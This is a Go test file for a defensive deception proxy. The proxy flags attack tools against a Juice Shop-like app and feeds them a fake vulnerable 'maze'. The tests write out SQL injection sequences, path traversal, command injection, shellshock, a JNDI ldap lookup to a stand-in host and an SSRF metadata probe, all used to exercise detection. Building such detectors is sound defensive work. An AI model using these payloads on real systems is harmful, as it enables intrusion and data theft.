package main

import (
	"bytes"
	"cmp"
	"context"
	"crypto/aes"
	"crypto/cipher"
	"crypto/pbkdf2"
	"crypto/sha256"
	"encoding/base64"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os/exec"
	"regexp"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"
)

// spa is a stand-in for an app like OWASP Juice Shop: unknown paths get the
// index page with 200, unknown API paths get a 500 that names the path.
type spa struct {
	mu   sync.Mutex
	seen []string
	hdr  http.Header // the last request to /echo
}

func (a *spa) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	w.Header().Set("X-Powered-By", "Express")
	w.Header().Set("X-Recruiting", "/#/jobs")
	a.mu.Lock()
	a.seen = append(a.seen, r.URL.RequestURI())
	a.mu.Unlock()
	switch {
	case r.URL.Path == "/robots.txt":
		io.WriteString(w, "User-agent: *\nDisallow: /ftp\n")
	case r.URL.Path == "/rest/user/whoami":
		w.Header().Set("Content-Type", "application/json")
		if r.Header.Get("Cookie") != "" || r.Header.Get("Authorization") != "" {
			io.WriteString(w, `{"user":{"email":"alice@private.example"}}`)
		} else {
			io.WriteString(w, `{"user":{}}`)
		}
	case r.URL.Path == "/echo":
		a.mu.Lock()
		a.hdr = r.Header.Clone()
		a.mu.Unlock()
		w.Header().Set("Content-Type", "text/plain")
		io.WriteString(w, "ok")
	case r.URL.Path == "/data.json":
		w.Header().Set("Content-Type", "application/json")
		w.Header().Set("ETag", `"data-v1"`)
		w.Header().Set("Cache-Control", "public, max-age=60")
		io.WriteString(w, `{"items":[1,2,3]}`)
	case r.URL.Path == "/upload":
		n, _ := io.Copy(io.Discard, r.Body)
		w.Header().Set("Content-Type", "text/plain")
		fmt.Fprintf(w, "got %d bytes", n)
	case r.URL.Path == "/big":
		// No Content-Length: sent in chunks, like a large rendered report.
		w.Header().Set("Content-Type", "text/html")
		chunk := strings.Repeat("x", 64<<10)
		for range 100 {
			io.WriteString(w, chunk)
			w.(http.Flusher).Flush()
		}
	case r.URL.Path == "/rest/products/search":
		w.Header().Set("Content-Type", "application/json")
		io.WriteString(w, `{"status":"success","data":[{"id":1,"name":"Apple Juice"}]}`)
	case strings.HasPrefix(r.URL.Path, "/api/"):
		w.Header().Set("Content-Type", "text/html")
		w.WriteHeader(500)
		io.WriteString(w, "<h1>Error: Unexpected path: "+r.URL.Path+"</h1>")
	default:
		w.Header().Set("Content-Type", "text/html; charset=UTF-8")
		w.Header().Set("ETag", `"home-v1"`)
		io.WriteString(w, "<html><head><title>OWASP Juice Shop</title></head><body><app-root></app-root></body></html>")
	}
}

func (a *spa) saw(sub string) bool {
	a.mu.Lock()
	defer a.mu.Unlock()
	for _, s := range a.seen {
		if strings.Contains(s, sub) {
			return true
		}
	}
	return false
}

func setup(t *testing.T) (*server, *spa, *httptest.Server) {
	return setupWith(t, nil)
}

func setupWith(t *testing.T, change func(*config)) (*server, *spa, *httptest.Server) {
	t.Helper()
	app := &spa{}
	upstream := httptest.NewServer(app)
	t.Cleanup(upstream.Close)
	up, _ := url.Parse(upstream.URL)
	cfg := config{threshold: 6, shield: true, bait: true, honey: []string{"/internal/", "/backup/"}}
	if change != nil {
		change(&cfg)
	}
	s := newServer(cfg, up, []byte("test-seed"), io.Discard)
	s.maze.sleep = func(context.Context, time.Duration) {}
	front := httptest.NewServer(s)
	t.Cleanup(front.Close)
	return s, app, front
}

func get(t *testing.T, base, p, ua string) (int, string) {
	t.Helper()
	req, _ := http.NewRequest("GET", base+p, nil)
	req.Header.Set("User-Agent", ua)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(b)
}

const browser = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36"

func TestPeopleGetTheRealAppWithBait(t *testing.T) {
	_, _, front := setup(t)
	code, body := get(t, front.URL, "/", browser)
	if code != 200 || !strings.Contains(body, "<app-root>") || !strings.Contains(body, "/internal/portal/") {
		t.Fatalf("index: %d %q", code, body)
	}
	_, robots := get(t, front.URL, "/robots.txt", browser)
	if !strings.Contains(robots, "Disallow: /ftp") || !strings.Contains(robots, "Disallow: /internal/") {
		t.Fatalf("robots: %q", robots)
	}
	// A person who mistypes a URL still gets the app's own answer.
	_, body = get(t, front.URL, "/.env", browser)
	if !strings.Contains(body, "<app-root>") {
		t.Fatalf("unflagged /.env should pass through, got %q", body)
	}
}

func TestToolsAreSentIntoTheMaze(t *testing.T) {
	_, _, front := setup(t)
	_, body := get(t, front.URL, "/.env", "sqlmap/1.8")
	if !strings.Contains(body, "ADMIN_DEFAULT_PASSWORD=") {
		t.Fatalf("flagged /.env should be the maze's, got %q", body)
	}
	// Unknown API paths answer 500 upstream; the fingerprint still catches them.
	code, body := get(t, front.URL, "/api/v2/users", "sqlmap/1.8")
	if code != 200 || !strings.Contains(body, `"data"`) {
		t.Fatalf("flagged unknown API path: %d %q", code, body)
	}
	// Real paths stay real.
	_, body = get(t, front.URL, "/rest/products/search?q=apple", "sqlmap/1.8")
	if !strings.Contains(body, "Apple Juice") {
		t.Fatalf("real endpoint changed: %q", body)
	}
}

// Maze answers wear the real app's headers, not a made-up nginx/PHP.
func TestMazeWearsTheAppsHeaders(t *testing.T) {
	_, _, front := setup(t)
	get(t, front.URL, "/", browser)
	req, _ := http.NewRequest("GET", front.URL+"/.env", nil)
	req.Header.Set("User-Agent", "sqlmap/1.8")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	h := resp.Header
	if h.Get("X-Powered-By") != "Express" || h.Get("X-Recruiting") != "/#/jobs" || h.Get("Server") != "" {
		t.Fatalf("maze headers: %v", h)
	}
}

func TestHoneyPathFlagsAnyone(t *testing.T) {
	s, _, front := setup(t)
	get(t, front.URL, "/internal/portal/", browser)
	for _, c := range s.det.snapshot() {
		if !c.Flagged {
			t.Fatal("honey path should flag the client")
		}
	}
}

func TestShieldKeepsPayloadsFromTheRealApp(t *testing.T) {
	_, app, front := setup(t)
	get(t, front.URL, "/rest/products/search?q=apple", "curl/8.5.0")
	_, body := get(t, front.URL, "/rest/products/search?q="+url.QueryEscape("')) UNION SELECT id,email,password FROM Users--"), "curl/8.5.0")
	if app.saw("UNION") {
		t.Fatal("payload reached the real app")
	}
	if !strings.Contains(body, "Apple Juice") {
		t.Fatalf("shield should replay the ordinary answer, got %q", body)
	}
}

func TestSameURLSameContent(t *testing.T) {
	a := newMaze([]byte("k"), nil)
	b := newMaze([]byte("k"), nil)
	for _, p := range []string{"/backup/", "/backup/db/users_2026-03-01.sql", "/api/v2/internal/users?page=2", "/internal/portal/reports/"} {
		ra, rb := httptest.NewRecorder(), httptest.NewRecorder()
		a.serve(ra, httptest.NewRequest("GET", p, nil), nil, kindNone)
		b.serve(rb, httptest.NewRequest("GET", p, nil), nil, kindNone)
		if ra.Body.String() != rb.Body.String() {
			t.Fatalf("%s differs between runs", p)
		}
	}
	c := newMaze([]byte("other"), nil)
	rc := httptest.NewRecorder()
	c.serve(rc, httptest.NewRequest("GET", "/backup/", nil), nil, kindNone)
	ra := httptest.NewRecorder()
	a.serve(ra, httptest.NewRequest("GET", "/backup/", nil), nil, kindNone)
	if rc.Body.String() == ra.Body.String() {
		t.Fatal("a different seed should give a different maze")
	}
}

func TestFakeSQLInjectionWalksLikeTheRealThing(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	slept := time.Duration(0)
	m.sleep = func(_ context.Context, d time.Duration) { slept += d }
	param := ""
	call := func(q string) (int, string) {
		rec := httptest.NewRecorder()
		r := httptest.NewRequest("GET", "/api/v2/internal/orders?"+param+"="+url.QueryEscape(q), nil)
		kind := payloadKind(r.URL.Path, r.URL.RawQuery, nil)
		m.serve(rec, r, nil, kind)
		return rec.Code, rec.Body.String()
	}
	// A third of parameters are drawn "safe"; use the first injectable one.
	for _, p := range []string{"sort", "q", "filter", "id", "status"} {
		param = p
		if code, _ := call("updated_at'"); code == 500 {
			break
		}
		param = ""
	}
	if param == "" {
		t.Fatal("no injectable parameter among five")
	}
	if _, b := call("updated_at'"); !strings.Contains(b, "SQL syntax") {
		t.Fatalf("quote should give a syntax error: %q", b)
	}
	call("x' AND SLEEP(5)-- -")
	if slept != 5*time.Second {
		t.Fatalf("SLEEP(5) slept %v", slept)
	}
	width := 0
	for n := 1; n <= 10; n++ {
		cols := strings.TrimSuffix(strings.Repeat("NULL,", n), ",")
		if code, _ := call("x' UNION SELECT " + cols + "-- -"); code == 200 {
			width = n
			break
		}
	}
	if width == 0 {
		t.Fatal("no UNION width worked")
	}
	exprs := []string{"database()"}
	for len(exprs) < width {
		exprs = append(exprs, "NULL")
	}
	_, b := call("x' UNION SELECT " + strings.Join(exprs, ",") + "-- -")
	if !strings.Contains(b, m.t().DB) {
		t.Fatalf("database() not reflected: %q", b)
	}
	exprs[0] = "group_concat(table_name)"
	_, b = call("x' UNION SELECT " + strings.Join(exprs, ",") + " FROM information_schema.tables WHERE table_schema=database()-- -")
	if !strings.Contains(b, "users") && !strings.Contains(b, "sessions") && !strings.Contains(b, "settings") {
		t.Fatalf("no tables listed: %q", b)
	}
}

// An agent that injects into the record id of a REST path must see one
// consistent database, however it spells its spaces.
func TestPathInjectionWalksLikeTheRealThing(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	res := ""
	call := func(payload string) (int, string) {
		u := &url.URL{Path: "/api/" + res + "/" + payload}
		r := httptest.NewRequest("GET", u.EscapedPath(), nil)
		rec := httptest.NewRecorder()
		m.serve(rec, r, nil, payloadKind(r.URL.Path, r.URL.RawQuery, nil))
		return rec.Code, rec.Body.String()
	}
	for _, x := range []string{"products", "orders", "users", "invoices", "tickets"} {
		res = x
		if code, _ := call("7'"); code == 500 {
			break
		}
		res = ""
	}
	if res == "" {
		t.Fatal("no injectable resource among five")
	}
	if _, b := call("7'"); !strings.Contains(b, "SQL syntax") {
		t.Fatalf("quote should give a syntax error: %q", b)
	}
	if _, b := call("7 AND 1=1--"); !strings.Contains(b, `"id": 7`) {
		t.Fatalf("a true condition should show record 7: %q", b)
	}
	if _, b := call("7 AND 1=2--"); !strings.Contains(b, `"total": 0`) {
		t.Fatalf("a false condition should show nothing: %q", b)
	}
	width := 0
	for n := 1; n <= 10; n++ {
		cols := strings.TrimSuffix(strings.Repeat("NULL,", n), ",")
		if code, _ := call("7 UNION SELECT " + cols + "--"); code == 200 {
			width = n
			break
		}
	}
	if width == 0 {
		t.Fatal("no UNION width worked")
	}
	exprs := []string{"database()"}
	for len(exprs) < width {
		exprs = append(exprs, "NULL")
	}
	_, spaced := call("7 UNION SELECT " + strings.Join(exprs, ",") + "--")
	_, commented := call("7/**/UNION/**/SELECT/**/" + strings.Join(exprs, ",") + "--")
	if !strings.Contains(spaced, m.t().DB) || spaced != commented {
		t.Fatalf("database() should be reflected the same either way:\n%s\n%s", spaced, commented)
	}
}

func TestPathInjection(t *testing.T) {
	for _, c := range []struct{ in, at, val string }{
		{"/api/orders/7' OR 1=1--", "/api/orders/7", "7' OR 1=1--"},
		{"/api/orders/7/**/UNION/**/SELECT/**/1--", "/api/orders/7", "7/**/UNION/**/SELECT/**/1--"},
		{"/api/orders/**/UNION/**/SELECT/**/1--", "/api/orders", "**/UNION/**/SELECT/**/1--"},
		{"/api/orders/7", "", ""},
		{"/static/main.css", "", ""},
	} {
		if at, val := pathInjection(c.in); at != c.at || val != c.val {
			t.Errorf("pathInjection(%q) = %q, %q; want %q, %q", c.in, at, val, c.at, c.val)
		}
	}
}

func TestLeakedCredentialsOpenTheFakeAdmin(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	rec := httptest.NewRecorder()
	m.serve(rec, httptest.NewRequest("GET", "/internal/portal/admin/", nil), nil, kindNone)
	if rec.Code != http.StatusFound {
		t.Fatalf("admin without a session: %d", rec.Code)
	}
	user := m.user(0)
	form := url.Values{"username": {user}, "password": {m.password(user)}}
	req := httptest.NewRequest("POST", "/internal/portal/login", strings.NewReader(form.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	rec = httptest.NewRecorder()
	m.serve(rec, req, []byte(form.Encode()), kindNone)
	if rec.Code != 200 || !strings.Contains(rec.Body.String(), `"token"`) {
		t.Fatalf("login with leaked creds: %d %s", rec.Code, rec.Body.String())
	}
	cookie := rec.Result().Cookies()[0]
	req = httptest.NewRequest("GET", "/internal/portal/admin/", nil)
	req.AddCookie(cookie)
	rec = httptest.NewRecorder()
	m.serve(rec, req, nil, kindNone)
	if rec.Code != 200 {
		t.Fatalf("admin with session: %d", rec.Code)
	}
	// alg "none" is accepted too.
	none := b64url(`{"alg":"none","typ":"JWT"}`) + "." + b64url(`{"sub":"x","role":"admin"}`) + "."
	req = httptest.NewRequest("GET", "/api/v2/internal/admin/keys", nil)
	req.Header.Set("Authorization", "Bearer "+none)
	rec = httptest.NewRecorder()
	m.serve(rec, req, nil, kindNone)
	if rec.Code != 200 {
		t.Fatalf("alg none: %d", rec.Code)
	}
}

func TestEnvFileLeaksWorkingCredentials(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	rec := httptest.NewRecorder()
	m.serve(rec, httptest.NewRequest("GET", "/backup/.env", nil), nil, kindNone)
	if !strings.Contains(rec.Body.String(), "ADMIN_DEFAULT_PASSWORD="+m.password(m.user(0))) {
		t.Fatalf(".env should leak the admin password that the login accepts")
	}
}

func TestPeopleAreNotFlagged(t *testing.T) {
	d := newDetector(6)
	for _, p := range []string{"/", "/products", "/search", "/about", "/cart", "/login", "/favicon.ico", "/missing-page"} {
		d.observe("1.2.3.4", "GET", p, "q=O'Brien", browser, nil, nil)
	}
	if d.isFlagged("1.2.3.4") {
		t.Fatalf("browser flagged: %+v", d.snapshot()["1.2.3.4"])
	}
}

func TestPayloadKinds(t *testing.T) {
	cases := map[string]string{
		"id=1 UNION SELECT 1,2,3":         kindSQLi,
		"file=../../../../etc/passwd":     kindTraversal,
		"host=127.0.0.1;id":               kindCmd,
		"name={{7*7}}":                    kindSSTI,
		"url=http://169.254.169.254/":     kindSSRF,
		"q=<script>alert(1)</script>":     kindXSS,
		"q=shoes":                         kindNone,
		"x=${jndi:ldap://a/b}":            kindJNDI,
		"sort=updated_at' AND SLEEP(5)--": kindSQLi,
		// Things people write that are not SQL.
		"q=I'm from Seoul -- love it": kindNone,
		"q=pros || cons":              kindNone,
		"q=group by name":             kindNone,
		"q=rock 'n' roll":             kindNone,
		"q=Q&A -- answers":            kindNone,
		"sort=desc":                   kindNone,
		// SQL that needs no quote, from lab run 3.
		"id=1 AND CAST(('a' AS INT))=1--": kindSQLi,
		"q=tom and jerry (1940)":          kindNone,
		// MongoDB query operators, from lab run 3.
		"id[$gt]=0":                kindNoSQL,
		"name[$regex]=.*":          kindNoSQL,
		"$where=1":                 kindNoSQL,
		`filter={"age":{"$gt":1}}`: kindNoSQL,
		"q=$5 off":                 kindNone,
		"q=$internal costs":        kindNone,
	}
	for q, want := range cases {
		if got := payloadKind("/x", url.QueryEscape(q), nil); got != want {
			// the detector also sees the raw query
			if got2 := payloadKind("/x", q, nil); got2 != want {
				t.Errorf("%q: got %q/%q want %q", q, got, got2, want)
			}
		}
	}
}

func TestInjectComment(t *testing.T) {
	out := injectComment([]byte("<html><body>x</BODY></html>"), "<!-- c -->")
	if !bytes.Contains(out, []byte("x<!-- c -->\n</BODY>")) {
		t.Fatalf("%s", out)
	}
}

func TestBoundedMapStopsGrowing(t *testing.T) {
	b := boundedMap{limit: 3}
	for i := 0; i < 10; i++ {
		b.Store(strings.Repeat("k", i+1), i)
	}
	n := 0
	b.m.Range(func(any, any) bool { n++; return true })
	if n != 3 || !b.Full() {
		t.Fatalf("stored %d keys, want 3", n)
	}
	b.Store("k", 99) // updating an existing key still works
	if v, _ := b.Load("k"); v != 99 {
		t.Fatalf("update lost: %v", v)
	}
}

func TestToolUserAgentCaughtAfterCurl(t *testing.T) {
	d := newDetector(6)
	d.observe("9.9.9.9", "GET", "/", "", "curl/8.5.0", nil, nil)
	d.observe("9.9.9.9", "GET", "/", "", "curl/8.5.0", nil, nil)
	if d.isFlagged("9.9.9.9") {
		t.Fatal("curl alone should not flag")
	}
	d.observe("9.9.9.9", "GET", "/", "", "sqlmap/1.8#stable", nil, nil)
	if !d.isFlagged("9.9.9.9") {
		t.Fatal("sqlmap after curl should flag")
	}
}

func counted(s *server, d string) int64 {
	if v, ok := s.counters.Load(d); ok {
		return v.(*atomic.Int64).Load()
	}
	return 0
}

// Observe mode decides as usual, logs it, and changes nothing.
func TestObserveChangesNothing(t *testing.T) {
	s, app, front := setupWith(t, func(c *config) { c.observe = true })
	_, body := get(t, front.URL, "/", browser)
	if strings.Contains(body, "/internal/portal/") {
		t.Fatal("observe mode should add no bait")
	}
	_, body = get(t, front.URL, "/.env", "sqlmap/1.8")
	if !strings.Contains(body, "<app-root>") {
		t.Fatalf("observe mode should pass /.env through, got %q", body)
	}
	get(t, front.URL, "/rest/products/search?q=apple", "sqlmap/1.8")
	get(t, front.URL, "/rest/products/search?q="+url.QueryEscape("' UNION SELECT 1--"), "sqlmap/1.8")
	if !app.saw("UNION") {
		t.Fatal("observe mode should let the payload through")
	}
	if counted(s, "observe:maze:missing") != 1 || counted(s, "observe:shield") != 1 {
		t.Fatalf("observed decisions not logged: missing=%d shield=%d", counted(s, "observe:maze:missing"), counted(s, "observe:shield"))
	}
}

func TestAllowedClientsAreNeverFlagged(t *testing.T) {
	s, _, front := setupWith(t, func(c *config) {
		c.allow, _ = parseAllow("127.0.0.0/8")
	})
	_, body := get(t, front.URL, "/.env", "sqlmap/1.8")
	if !strings.Contains(body, "<app-root>") {
		t.Fatalf("allowed client got the maze: %q", body)
	}
	get(t, front.URL, "/internal/portal/", "sqlmap/1.8")
	for _, c := range s.det.snapshot() {
		if c.Flagged {
			t.Fatal("allowed client was flagged")
		}
	}
	if counted(s, "pass:allow") != 2 {
		t.Fatalf("pass:allow = %d", counted(s, "pass:allow"))
	}
}

// Behind a proxy, only the address the proxy appended can be trusted.
func TestForwardedForUsesTheProxysEntry(t *testing.T) {
	s := &server{cfg: config{trustXFF: true}}
	r := httptest.NewRequest("GET", "/", nil)
	r.Header.Add("X-Forwarded-For", "6.6.6.6, 1.2.3.4")
	r.Header.Add("X-Forwarded-For", "203.0.113.9")
	if got := s.clientKey(r); got != "203.0.113.9" {
		t.Fatalf("clientKey = %q", got)
	}
}

func TestParseAllow(t *testing.T) {
	nets, err := parseAllow(" 10.0.0.0/8, 203.0.113.7 ,2001:db8::1")
	if err != nil || len(nets) != 3 || nets[1].String() != "203.0.113.7/32" || nets[2].String() != "2001:db8::1/128" {
		t.Fatalf("parseAllow: %v %v", nets, err)
	}
	if _, err := parseAllow("not-an-ip"); err == nil {
		t.Fatal("bad entry accepted")
	}
}

// The maze takes the app's name from its home page, before anyone arrives.
func TestMazeWearsTheAppsName(t *testing.T) {
	s, _, front := setup(t)
	s.warmUp(1)
	if s.maze.t().Org != "OWASP Juice Shop" || s.maze.t().Domain != "juice-shop.internal" {
		t.Fatalf("theme: %+v", *s.maze.t())
	}
	_, body := get(t, front.URL, "/internal/portal/login", "sqlmap/1.8")
	if !strings.Contains(body, "OWASP Juice Shop") {
		t.Fatalf("maze page should carry the app's name: %q", body)
	}
	// Once the maze has spoken, its name stays.
	if s.maze.adopt("Other Corp") {
		t.Fatal("name changed after the maze answered")
	}
}

func TestThemeFor(t *testing.T) {
	for in, want := range map[string]string{
		"OWASP Juice Shop":      "OWASP Juice Shop",
		"Home | Acme Corp":      "Acme Corp",
		"Acme Corp - Dashboard": "Acme Corp",
		"Welcome &amp; Acme":    "Welcome & Acme",
		"":                      "",
		strings.Repeat("x", 80): "",
	} {
		th, ok := themeFor(in)
		if got := th.Org; got != want || ok != (want != "") {
			t.Errorf("themeFor(%q) = %q, %v", in, got, ok)
		}
	}
}

// XSS sent to an API gets JSON back, as an API would answer.
func TestAPIAnswersXSSInJSON(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	rec := httptest.NewRecorder()
	r := httptest.NewRequest("GET", "/api/products/search?q="+url.QueryEscape("<script>alert(1)</script>"), nil)
	m.serve(rec, r, nil, kindXSS)
	if !strings.HasPrefix(rec.Header().Get("Content-Type"), "application/json") || !strings.Contains(rec.Body.String(), `"query"`) {
		t.Fatalf("API XSS answer: %s %q", rec.Header().Get("Content-Type"), rec.Body.String())
	}
}

// The shield replays answers to attackers, so it must never replay what a
// signed-in user was shown. It asks the app itself, anonymously, instead.
func TestShieldNeverReplaysAPrivateAnswer(t *testing.T) {
	_, app, front := setup(t)
	req, _ := http.NewRequest("GET", front.URL+"/rest/user/whoami", nil)
	req.Header.Set("User-Agent", browser)
	req.Header.Set("Cookie", "token=alice-session")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if !strings.Contains(string(b), "alice@private.example") {
		t.Fatalf("signed-in user should get their own answer: %q", b)
	}
	_, body := get(t, front.URL, "/rest/user/whoami?id="+url.QueryEscape("1' OR 1=1--"), "sqlmap/1.8")
	if strings.Contains(body, "alice") {
		t.Fatalf("shield leaked a signed-in user's answer: %q", body)
	}
	if body != `{"user":{}}` {
		t.Fatalf("shield should give the anonymous answer, got %q", body)
	}
	if app.saw("OR 1=1") || app.saw("OR+1") {
		t.Fatal("payload reached the real app")
	}
}

func TestLargeRequestBodyReachesTheAppWhole(t *testing.T) {
	_, _, front := setup(t)
	big := bytes.Repeat([]byte("a"), 3<<20)
	req, _ := http.NewRequest("POST", front.URL+"/upload", bytes.NewReader(big))
	req.Header.Set("User-Agent", browser)
	req.Header.Set("Content-Type", "application/octet-stream")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	b, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if want := fmt.Sprintf("got %d bytes", len(big)); string(b) != want {
		t.Fatalf("app got %q, want %q", b, want)
	}
}

func TestLargeAnswerReachesTheClientWhole(t *testing.T) {
	_, _, front := setup(t)
	_, body := get(t, front.URL, "/big", browser)
	if len(body) != 100*64<<10 {
		t.Fatalf("got %d bytes, want %d", len(body), 100*64<<10)
	}
}

func TestDetectorMemoryIsBounded(t *testing.T) {
	d := newDetector(6)
	d.max = 100
	d.observe("6.6.6.6", "GET", "/", "", "sqlmap/1.8", nil, nil) // flagged
	for i := range 1000 {
		d.observe(fmt.Sprintf("10.0.%d.%d", i/256, i%256), "GET", "/", "", browser, nil, nil)
	}
	if n := len(d.snapshot()); n > 100 {
		t.Fatalf("remembers %d clients, limit 100", n)
	}
	if !d.isFlagged("6.6.6.6") {
		t.Fatal("a flagged client was forgotten before unflagged ones")
	}
}

func TestIPv6ClientsAreGroupedBySlash64(t *testing.T) {
	a, b := groupKey("2001:db8:1:2::aaaa"), groupKey("2001:db8:1:2:ffff::1")
	if a != b || a != "2001:db8:1:2::/64" {
		t.Fatalf("groupKey: %q %q", a, b)
	}
	if groupKey("2001:db8:1:3::1") == a {
		t.Fatal("another /64 should be another client")
	}
	if groupKey("203.0.113.7") != "203.0.113.7" {
		t.Fatal("IPv4 addresses stay as they are")
	}
}

func TestPayloadsHiddenFromTheDetector(t *testing.T) {
	h := http.Header{}
	h.Set("X-Api-Version", "${${lower:j}ndi:ldap://x.example/a}")
	if headerKind(h) != kindJNDI {
		t.Error("obfuscated JNDI in a header")
	}
	h = http.Header{}
	h.Set("User-Agent", "() { :; }; /bin/bash -c 'id'")
	if headerKind(h) != kindCmd {
		t.Error("shellshock in a header")
	}
	h = http.Header{}
	h.Set("Referer", "https://shop.example/search?q=O'Brien")
	h.Set("Cookie", "pref={\"a\":1}; theme=dark")
	if k := headerKind(h); k != kindNone {
		t.Errorf("ordinary headers read as %q", k)
	}
	if k := payloadKind("/rest/user/login", "", []byte(`{"email":"' OR 1=1--","password":"x"}`)); k != kindSQLi {
		t.Errorf("JSON-escaped quote: %q", k)
	}
	if k := payloadKind("/download", "file=%252e%252e%252f%252e%252e%252fetc%252fpasswd", nil); k != kindTraversal {
		t.Errorf("double-encoded traversal: %q", k)
	}
	if k := payloadKind("/search", "q=x'+OR+1=1--", nil); k != kindSQLi {
		t.Errorf("form-encoded spaces: %q", k)
	}
}

func TestDetectStack(t *testing.T) {
	for _, c := range []struct {
		want string
		h    http.Header
	}{
		{"node", http.Header{"X-Powered-By": {"Express"}}},
		{"php", http.Header{"Set-Cookie": {"PHPSESSID=abc; path=/"}}},
		{"dotnet", http.Header{"Server": {"Kestrel"}}},
		{"java", http.Header{"Set-Cookie": {"JSESSIONID=1; Path=/; HttpOnly"}}},
		{"python", http.Header{"Server": {"gunicorn"}}},
		{"", http.Header{"Server": {"nginx"}, "Keep-Alive": {"timeout=5, max=100"}, "Etag": {`"5f3e1a2b-2700"`}}},
		// Juice Shop hides X-Powered-By, but not Express's ETag or Node's keep-alive.
		{"node", http.Header{"X-Recruiting": {"/#/jobs"}, "Etag": {`W/"6953-ao6RF3k6u/p62dvZzPmJXtRmY9s"`}}},
		{"node", http.Header{"Etag": {`W/"2700-1a256f57e78"`}, "Keep-Alive": {"timeout=5"}}},
	} {
		if got := detectStack(c.h); got != c.want {
			t.Errorf("detectStack(%v) = %q, want %q", c.h, got, c.want)
		}
	}
	if st, ok := stackFor("node/postgres"); !ok || st.Name != "node" || st.DB != "postgres" {
		t.Errorf("stackFor(node/postgres) = %+v, %v", st, ok)
	}
	for _, bad := range []string{"cobol", "node/oracle"} {
		if _, ok := stackFor(bad); ok {
			t.Errorf("stackFor(%q) accepted", bad)
		}
	}
}

// injectable finds a parameter of /api/v2/internal/orders the maze treats as
// injectable, and returns a function that sends a payload in it.
func injectable(t *testing.T, m *maze) func(string) (int, string) {
	t.Helper()
	param := ""
	call := func(q string) (int, string) {
		rec := httptest.NewRecorder()
		r := httptest.NewRequest("GET", "/api/v2/internal/orders?"+param+"="+url.QueryEscape(q), nil)
		m.serve(rec, r, nil, payloadKind(r.URL.Path, r.URL.RawQuery, nil))
		return rec.Code, rec.Body.String()
	}
	for _, p := range []string{"sort", "q", "filter", "id", "status"} {
		if param = p; func() bool { c, _ := call("x'"); return c == 500 }() {
			return call
		}
	}
	t.Fatal("no injectable parameter among five")
	return nil
}

// Each stack's maze answers a SQL injection in its own database's words.
func TestSQLInjectionSpeaksTheAppsDialect(t *testing.T) {
	for _, c := range []struct{ stack, driver, syntax, columns, version string }{
		{"php", "PDOException", "You have an error in your SQL syntax", "different number of columns", "8.0.36"},
		{"node", "SequelizeDatabaseError", "SQLITE_ERROR: unrecognized token", "do not have the same number of result columns", "3.45.1"},
		{"python", "psycopg2", "unterminated quoted string", "each UNION query must have the same number of columns", "PostgreSQL 15.6"},
		{"java", "PSQLException", "unterminated quoted string", "each UNION query must have the same number of columns", "PostgreSQL 15.6"},
		{"dotnet", "SqlException", "Unclosed quotation mark", "equal number of expressions", "Microsoft SQL Server 2022"},
	} {
		t.Run(c.stack, func(t *testing.T) {
			m := newMaze([]byte("k"), nil)
			st, _ := stackFor(c.stack)
			m.setStack(st)
			slept := time.Duration(0)
			m.sleep = func(_ context.Context, d time.Duration) { slept += d }
			call := injectable(t, m)
			_, b := call("x'")
			if !strings.Contains(b, c.driver) || !strings.Contains(b, c.syntax) {
				t.Fatalf("quote error should name %s and say %q: %q", c.driver, c.syntax, b)
			}
			if c.stack != "php" && (strings.Contains(b, "PDO") || strings.Contains(b, "MySQL")) {
				t.Fatalf("PHP or MySQL in a %s error: %q", c.stack, b)
			}
			if _, b = call("x' UNION SELECT NULL-- -"); !strings.Contains(b, c.columns) {
				t.Fatalf("UNION width error: %q", b)
			}
			width := 0
			for n := 2; n <= 10 && width == 0; n++ {
				exprs := append([]string{"version()"}, strings.Split(strings.Repeat("NULL,", n-1), ",")[:n-1]...)
				if c.stack == "node" {
					exprs[0] = "sqlite_version()"
				} else if c.stack == "dotnet" {
					exprs[0] = "@@version"
				}
				if code, b := call("x' UNION SELECT " + strings.Join(exprs, ",") + "-- -"); code == 200 {
					width = n
					if !strings.Contains(b, c.version) {
						t.Fatalf("version not reflected: %q", b)
					}
				}
			}
			if width == 0 {
				t.Fatal("no UNION width worked")
			}
			if c.stack != "php" {
				if _, b = call("x' AND SLEEP(5)-- -"); slept != 0 || !strings.Contains(strings.ToLower(b), "sleep") {
					t.Fatalf("MySQL's SLEEP should fail here, not wait: slept %v, %q", slept, b)
				}
			}
		})
	}
}

// SQLite has no information_schema: the agent must find sqlite_master.
func TestSQLiteSchemaLivesInSqliteMaster(t *testing.T) {
	m := newMaze([]byte("k"), nil)
	st, _ := stackFor("node")
	m.setStack(st)
	call := injectable(t, m)
	width := 0
	for n := 1; n <= 10 && width == 0; n++ {
		if code, _ := call("x' UNION SELECT " + strings.TrimSuffix(strings.Repeat("NULL,", n), ",") + "-- -"); code == 200 {
			width = n
		}
	}
	rest := strings.Repeat(",NULL", width-1)
	if _, b := call("x' UNION SELECT group_concat(table_name)" + rest + " FROM information_schema.tables-- -"); !strings.Contains(b, "no such table: information_schema.tables") {
		t.Fatalf("information_schema on SQLite: %q", b)
	}
	_, b := call("x' UNION SELECT group_concat(name)" + rest + " FROM sqlite_master WHERE type='table'-- -")
	if !strings.Contains(b, m.tables("/api/v2/internal/orders")[0]) {
		t.Fatalf("sqlite_master should list the tables: %q", b)
	}
	if _, b = call("x' UNION SELECT group_concat(sql)" + rest + " FROM sqlite_master-- -"); !strings.Contains(b, "CREATE TABLE") {
		t.Fatalf("sqlite_master.sql should hold CREATE statements: %q", b)
	}
}

// A maze that claims Node says nothing of PHP anywhere an agent can look.
